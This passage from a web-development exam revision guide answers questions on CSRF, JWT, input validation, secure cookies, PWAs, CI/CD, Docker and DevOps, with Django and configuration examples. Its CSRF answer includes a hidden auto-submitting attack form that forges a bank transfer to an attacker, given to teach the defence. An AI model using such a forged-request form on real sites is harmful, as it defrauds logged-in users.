8. **Regular security audits** — use SQLMap, OWASP ZAP to test for vulnerabilities

---

**Q5. What is CSRF? How does it work and how can it be prevented in Django? [2072, 2074, 2076, 2078]**

**Answer:**

**CSRF (Cross-Site Request Forgery)** tricks an authenticated user into unknowingly submitting a malicious request to a website they're logged into, exploiting the browser's automatic cookie sending behavior.

**How it works:**
1. Victim logs into `bank.com` (session cookie saved in browser)
2. Attacker creates `evil.com` with a hidden form:
   ```html
   <form action="https://bank.com/transfer" method="POST">
     <input name="amount" value="100000" type="hidden">
     <input name="to" value="ATTACKER" type="hidden">
   </form>
   <script>document.forms[0].submit()</script>
   ```
3. Victim visits `evil.com` — form auto-submits
4. Browser sends session cookie with the request to `bank.com`
5. Bank processes transfer believing it's a legitimate user action

**Prevention in Django:**

1. **CSRF Token (primary defense):**
```html
<form method="POST">
    {% csrf_token %}  {# Generates hidden field with token #}
    ...
</form>
```
Django verifies the token on every POST. Attackers can't forge it because they don't know the token value.

2. **SameSite Cookie:**
```python
SESSION_COOKIE_SAMESITE = 'Lax'  # Cookie not sent with cross-site requests
```

3. **CsrfViewMiddleware** is included by default in Django — provides automatic protection for all forms using `{% csrf_token %}`.

---

**Q6. Explain JWT security. What are the best practices for using JWT safely? [2075, 2079, 2080]**

**Answer:**

**JWT (JSON Web Token)** is a compact, URL-safe token format used for stateless authentication. It has three parts: Header, Payload, and Signature, joined by dots and base64-encoded.

**JWT Flow:**
1. User logs in → server creates JWT signed with secret key
2. Client stores JWT and sends it in `Authorization: Bearer <token>` header with each request
3. Server verifies signature and processes request (no need to query DB for session)

**JWT Security Best Practices:**

1. **Short access token expiry:** Access tokens should expire in 15 minutes to limit damage if stolen

2. **Use refresh tokens:** Long-lived refresh tokens (7 days) stored in HttpOnly cookies; exchange for new access tokens

3. **Store access tokens in memory:** NOT in localStorage (vulnerable to XSS) — store in JS memory variable

4. **Store refresh tokens in HttpOnly cookies:** JavaScript cannot access HttpOnly cookies, preventing XSS token theft

5. **Validate the `alg` header:** Always specify `algorithms=['HS256']` — reject `none` algorithm

6. **Use strong secret key:** Minimum 256-bit random key for HMAC; RSA key pair for RS256

7. **Use HTTPS:** JWT in Authorization header is exposed if sent over HTTP

8. **Include standard claims:** `exp` (expiry), `iat` (issued at), `nbf` (not before)

9. **Rotate refresh tokens:** Invalidate refresh token after each use (one-time use)

10. **Implement token blacklist:** For immediate logout, store invalidated tokens (until expiry) in Redis

---

**Q7. Describe input validation and sanitization. Why is server-side validation necessary? Provide code examples. [2073, 2076, 2079]**

**Answer:**

**Input Validation:** Checking whether input meets expected format, type, and constraints. Reject if it doesn't.
- Example: Is the email in valid format? Is age between 1-120? Is username alphanumeric?

**Input Sanitization:** Cleaning/transforming input to remove or neutralize dangerous content.
- Example: Strip HTML tags from comment text, HTML-encode `<` and `>`, trim whitespace

**Why Server-Side Validation is NECESSARY:**
Client-side validation (HTML5, JavaScript) can be bypassed:
```
1. Attacker opens DevTools → removes 'required' attribute → submits empty
2. Attacker disables JavaScript
3. Attacker sends raw HTTP request with curl/Postman (no browser forms)
4. Attacker modifies form values in DevTools before submission
```
Server receives the raw HTTP request and must validate everything independently.

**Validation Example (Django):**
```python
from rest_framework import serializers
import re

class UserRegistrationSerializer(serializers.Serializer):
    username = serializers.CharField(min_length=3, max_length=20)
    email = serializers.EmailField()
    age = serializers.IntegerField(min_value=18, max_value=120)
    phone = serializers.CharField()

    def validate_username(self, value):
        if not re.match(r'^[a-zA-Z0-9_]+$', value):
            raise serializers.ValidationError("Only alphanumeric characters allowed")
        return value

    def validate_phone(self, value):
        if not re.match(r'^(98|97)\d{8}$', value):
            raise serializers.ValidationError("Invalid Nepali phone number")
        return value
```

**Sanitization Example:**
```python
import bleach
import html

# For HTML content (comments, blog posts):
def sanitize_html(content):
    allowed_tags = ['p', 'b', 'i', 'em', 'strong', 'ul', 'li']
    return bleach.clean(content, tags=allowed_tags, strip=True)

# For plain text (escape HTML entities):
def sanitize_text(text):
    return html.escape(text)  # < → &lt;   > → &gt;   etc.
```

---

**Q8. What are secure cookie attributes? Explain HttpOnly, Secure, and SameSite with their security implications. [2074, 2077, 2080]**

**Answer:**

Secure cookie attributes control how cookies behave in the browser, providing protection against common attacks.

**1. HttpOnly**
- **Function:** Prevents client-side JavaScript from accessing the cookie
- **Security implication:** Even if an XSS attack succeeds and injects malicious JavaScript, `document.cookie` cannot read HttpOnly cookies — session tokens cannot be stolen
- **Usage:**
  ```python
  response.set_cookie('session', value='token', httponly=True)
  # document.cookie returns empty for HttpOnly cookies
  ```
- **Django setting:** `SESSION_COOKIE_HTTPONLY = True` (default)

**2. Secure**
- **Function:** Cookie is only sent over HTTPS connections, never over HTTP
- **Security implication:** Prevents session hijacking via network eavesdropping (man-in-the-middle attacks on unencrypted networks like public WiFi)
- **Usage:**
  ```python
  response.set_cookie('session', value='token', secure=True)
  # If user accidentally visits http:// version, cookie is not sent
  ```
- **Django setting:** `SESSION_COOKIE_SECURE = True`

**3. SameSite**
- **Function:** Controls when cookies are sent with cross-site requests
- **Values:**
  - `Strict`: Cookie never sent with cross-site requests → maximum CSRF protection but may break OAuth
  - `Lax`: Cookie sent only for top-level navigations (link clicks) but NOT for POST requests from other sites → balances usability and security
  - `None`: Cookie always sent (requires Secure=True) → needed for cross-site APIs
- **Security implication:** Prevents CSRF attacks because the session cookie is not sent with cross-site form submissions
- **Usage:**
  ```python
  response.set_cookie('session', value='token', samesite='Lax')
  ```
- **Django setting:** `SESSION_COOKIE_SAMESITE = 'Lax'`

**Complete Secure Cookie:**
```python
response.set_cookie(
    'session_id', value='secure_token',
    httponly=True,   # No XSS cookie theft
    secure=True,     # HTTPS only (no MITM)
    samesite='Lax',  # CSRF protection
    max_age=3600     # Expires in 1 hour
)
```

---

---

# Chapter 6 — Deployment and Modern Web Trends

---

**Q1. What is a Progressive Web Application (PWA)? List its key features and advantages. [2075, 2077, 2079]**

**Answer:**

A **Progressive Web Application (PWA)** is a web application that uses modern browser technologies (service workers, web app manifest, HTTPS) to deliver native app-like experiences — including offline functionality, push notifications, and home screen installation — through a standard browser.

**Key Features:**
- **Offline capability:** Works without internet via service worker caching
- **Installable:** Can be added to home screen from browser (no app store)
- **Push notifications:** Can notify users even when the app isn't open
- **Responsive:** Works on all screen sizes
- **Fast:** Pre-cached resources load instantly
- **Secure:** Must be served over HTTPS

**Advantages:**
1. No app store submission — instant updates, no approval process
2. Single codebase for all platforms
3. Smaller size than native apps
4. Discoverable via search engines
5. Works offline or on poor connections
6. Can send push notifications
7. Lower development cost than native apps

---

**Q2. Explain the role of Service Workers in PWAs. [2076, 2078, 2080]**

**Answer:**

A **service worker** is a JavaScript file that runs in the background in a separate thread from the main browser thread. It acts as a programmable proxy between the browser and the network.

**Key Capabilities:**
1. **Offline caching:** Intercepts network requests and serves cached responses when offline
2. **Background sync:** Queues failed requests and retries when connectivity returns
3. **Push notifications:** Receives and displays notifications even when the app is closed
4. **Cache management:** Pre-caches app shell during install for instant load

**Service Worker Lifecycle:**
```
Install → Activate → Fetch (intercept requests)
```

**Caching Strategies:**
- **Cache First:** Serve cached response; update cache in background (good for static assets)
- **Network First:** Try network; fall back to cache if offline (good for fresh data)
- **Stale While Revalidate:** Serve cache immediately; update in background (best UX balance)

**Example:**
```javascript
// Install: cache app shell
self.addEventListener('install', event => {
    event.waitUntil(
        caches.open('v1').then(cache => cache.addAll(['/index.html', '/app.css']))
    );
});

// Fetch: serve from cache or network
self.addEventListener('fetch', event => {
    event.respondWith(
        caches.match(event.request).then(cached => cached || fetch(event.request))
    );
});
```

---

**Q3. What is CI/CD? Explain its stages and benefits. [2074, 2076, 2078]**

**Answer:**

**CI/CD (Continuous Integration/Continuous Delivery)** is a DevOps practice that automates the software build, test, and deployment pipeline.

**CI (Continuous Integration):**
- Developers merge code to shared repository frequently (multiple times/day)
- Every merge triggers automated build and tests
- Goal: Detect integration problems early

**CD (Continuous Delivery):**
- Code is always in a deployable state
- Deployment to production requires a manual trigger
- Automated staging deployment

**CD (Continuous Deployment):**
- Every code change that passes all tests is automatically deployed to production
- No manual approval needed

**CI/CD Pipeline Stages:**
1. Code commit to Git
2. Automated build (compile, package)
3. Static analysis / linting
4. Unit tests
5. Integration tests
6. Build Docker image
7. Deploy to staging
8. Smoke tests on staging
9. Manual approval (for CD, auto for Continuous Deployment)
10. Deploy to production
11. Post-deployment monitoring

**Benefits:**
- Faster release cycles
- Early bug detection (cheaper to fix)
- Reduced manual errors in deployment
- Always deployable codebase
- Automated testing coverage
- Rapid feedback to developers

---

**Q4. Explain the types of software testing with examples. [2072, 2073, 2077]**

**Answer:**

**1. Unit Testing:** Tests individual functions/methods in isolation.
```python
def test_calculate_tax():
    assert calculate_tax(1000, 0.13) == 130  # 13% tax
```

**2. Integration Testing:** Tests how multiple components work together.
- Test: API endpoint + database — verify that creating a product via API actually saves to DB

**3. System Testing:** Tests the entire application as a whole against requirements.
- Full end-to-end functionality in a staging environment

**4. E2E Testing:** Tests user flows through the browser interface.
- Selenium: Visit site → search product → add to cart → checkout → verify order confirmation

**5. Performance Testing:** Tests behavior under load.
- Load test: 100 concurrent users on the product listing page
- Stress test: 10,000 users — at what point does it crash?

**6. Security Testing:** Tests for vulnerabilities.
- OWASP ZAP scan for XSS, SQL injection vulnerabilities

**7. Manual Testing:** Human tester explores the app without scripts.
- Exploratory testing to find unexpected UX issues

**Testing Pyramid:** Many unit tests (fast, cheap) → fewer integration tests → few E2E tests (slow, complex). This gives maximum coverage with minimum time cost.

---

**Q5. What is Docker? Explain its key concepts and how it's used in web application deployment. [2075, 2078, 2079]**

**Answer:**

**Docker** is an open-source platform for developing, shipping, and running applications in isolated containers.

**Problem Docker Solves:** "It works on my machine" — Docker ensures the application runs identically in development, testing, and production.

**Key Concepts:**

| Concept | Description |
|---------|-------------|
| **Image** | Read-only template for creating containers (like a class/blueprint) |
| **Container** | A running instance of an image (like an object instance) |
| **Dockerfile** | Script of instructions to build a Docker image |
| **Docker Hub** | Public registry for storing and sharing Docker images |
| **Volume** | Persistent storage that survives container restarts |
| **Docker Compose** | Tool for defining and running multi-container applications |

**Dockerfile for a Django App:**
```dockerfile
FROM python:3.11-slim
WORKDIR /app
COPY requirements.txt .
RUN pip install -r requirements.txt
COPY . .
EXPOSE 8000
CMD ["gunicorn", "myproject.wsgi:application", "--bind", "0.0.0.0:8000"]
```

**Benefits:**
- Consistent environments across dev/staging/production
- Isolation — each container has its own dependencies
- Easy scalability with container orchestration (Kubernetes)
- Fast deployment — images are pre-built
- Microservices-friendly — each service in its own container

**Production Stack with Docker Compose:**
- Django container (app server)
- PostgreSQL container (database)
- Redis container (cache/sessions)
- Nginx container (reverse proxy/static files)

---

**Q6. Explain responsive web design. What are media queries and how are they used? [2071, 2073, 2076]**

**Answer:**

**Responsive Web Design** creates web pages that adapt their layout and content to provide an optimal viewing experience on all devices (mobile, tablet, desktop) using a single HTML/CSS codebase.

**Core Techniques:**
1. Flexible grid layouts (CSS Flexbox/Grid)
2. Media queries
3. Responsive images (`srcset`, `max-width: 100%`)
4. Viewport meta tag (`<meta name="viewport" content="width=device-width, initial-scale=1">`)
5. Relative units (%, rem, vh, vw)

**Media Queries:** CSS rules that apply styles based on device/screen characteristics.

**Syntax:**
```css
@media (condition) { CSS rules }
```

**Example — Mobile-First Responsive Layout:**
```css
/* Mobile (base) */
.product-grid {
    display: grid;
    grid-template-columns: 1fr;  /* 1 column */
}

/* Tablet (768px+) */
@media (min-width: 768px) {
    .product-grid {
        grid-template-columns: repeat(2, 1fr);  /* 2 columns */
    }
}

/* Desktop (1024px+) */
@media (min-width: 1024px) {
    .product-grid {
        grid-template-columns: repeat(3, 1fr);  /* 3 columns */
    }
}
```

**Mobile-First Approach:** Design for mobile screens first, then use `min-width` media queries to add complexity for larger screens. This is preferred because most web traffic is from mobile, and it encourages content prioritization.

**Common Breakpoints:** 480px (mobile), 768px (tablet), 1024px (desktop), 1280px (large desktop).

---

**Q7. What is DevOps? How does it bridge development and operations? Explain the CI/CD pipeline with a GitHub Actions example. [2077, 2079, 2080]**

**Answer:**

**DevOps** is a culture and practice that unifies software development (Dev) and IT operations (Ops) to improve collaboration, automate processes, and deliver software faster and more reliably.

**DevOps Key Practices:**
- Continuous Integration and Delivery (CI/CD)
- Infrastructure as Code (manage servers via code)
- Automated testing
- Monitoring and logging
- Containerization (Docker, Kubernetes)
- Shift-left security (test security early)

**How DevOps Bridges Dev and Ops:**
- Developers write code with deployment in mind
- Operations team involved in architecture decisions
- Shared responsibility for production stability
- Automated pipeline from code to production
- Fast feedback loop via monitoring

**GitHub Actions CI/CD Pipeline:**
```yaml
name: Django CI/CD

on:
  push:
    branches: [main]

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - name: Set up Python
        uses: actions/setup-python@v4
        with: {python-version: '3.11'}
      - name: Install dependencies
        run: pip install -r requirements.txt
      - name: Run tests
        run: python manage.py test
      - name: Run linter
        run: flake8 .

  deploy:
    needs: test   # Only deploy if tests pass
    runs-on: ubuntu-latest
    steps:
      - name: Build Docker image
        run: docker build -t myapp:${{ github.sha }} .
      - name: Push to registry
        run: docker push registry.example.com/myapp:latest
      - name: Deploy to server
        run: ssh deploy@prod.example.com 'docker-compose pull && docker-compose up -d'
```

**Pipeline Flow:**
```
git push → GitHub Actions triggered →
  [1. Checkout code]
  [2. Install dependencies]
  [3. Run linter]
  [4. Run unit tests]
  [5. Run integration tests]
  [6. Build Docker image]
  [7. Deploy to staging]
  [8. Deploy to production]
→ Slack notification: "Deployment successful!"
```

---

**Q8. What is full-stack web development? Describe the frontend, backend, and database layers and how they integrate. [2071, 2072, 2074]**

**Answer:**

**Full-stack web development** encompasses working on all three layers of a web application: the frontend (client-side), backend (server-side), and database.

**1. Frontend (Presentation Layer):**
- What the user sees and interacts with in the browser
- Technologies: HTML5 (structure), CSS3 (styling), JavaScript (interactivity)
- Frameworks: React, Vue, Angular
- Responsibilities: UI rendering, user input handling, calling backend APIs

**2. Backend (Application Layer):**
- Runs on the server; handles business logic
- Technologies: Django, Node.js, Flask, Spring Boot
- Responsibilities: Processing requests, authentication, authorization, calling the database, returning responses

**3. Database (Data Layer):**
- Stores and retrieves persistent data
- Relational: PostgreSQL, MySQL (structured data, ACID)
- NoSQL: MongoDB (documents), Redis (key-value cache)
- Responsibilities: Data storage, queries, transactions

**Integration Flow (Modern SPA + REST API):**
```
1. User opens browser → loads React app (HTML/CSS/JS bundle)
2. React app makes API call: GET /api/v1/products/
3. Django backend receives request, authenticates user via JWT
4. Django queries PostgreSQL: SELECT * FROM products
5. Django serializes results to JSON, returns 200 response
6. React renders products on screen
7. User clicks "Add to Cart" → POST /api/v1/cart/items/
8. Django validates, saves to database, returns 201 Created
9. React updates cart count in UI
```

This separation of frontend and backend (via REST API) allows:
- Independent deployment of frontend and backend
- Mobile apps can use the same backend API
- Different teams can work on frontend/backend simultaneously

---

*End of Q&A Revision — Chapters 3, 4, 5 & 6*
